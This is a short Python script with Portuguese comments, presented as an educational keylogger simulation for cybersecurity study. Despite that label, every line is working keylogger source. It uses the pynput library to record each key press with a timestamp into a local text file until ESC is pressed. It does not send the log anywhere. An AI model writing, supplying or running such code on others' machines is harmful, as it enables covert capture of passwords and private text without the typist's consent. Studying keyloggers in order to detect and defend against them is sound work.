# Nome do Arquivo: keylogger_sim.py
# Autor: [Seu Nome]
# Descrição: Simulação educacional de captura de teclas para estudo de cibersegurança.

from pynput.keyboard import Listener, Key
import logging
import os

# Configuração do local de armazenamento do log (arquivo de texto)
log_dir = ""
logging.basicConfig(filename=(log_dir + "key_log.txt"), 
                    level=logging.DEBUG, 
                    format='%(asctime)s: %(message)s')

def on_press(key):
    """
    Função acionada toda vez que uma tecla é pressionada.
    """
    try:
        # Registra teclas alfanuméricas normais
        logging.info(str(key))
    except Exception as e:
        print(f"Erro ao capturar tecla: {e}")

def on_release(key):
    """
    Função para interromper o malware simulado.
    Pressionar 'ESC' para o script.
    """
    if key == Key.esc:
        print("[*] Simulação encerrada. Dados salvos em key_log.txt")
        # Retornar False para o Listener encerra o loop
        return False

# Início da escuta do teclado
print("[*] Iniciando captura de teclas... (Pressione ESC para sair)")
with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()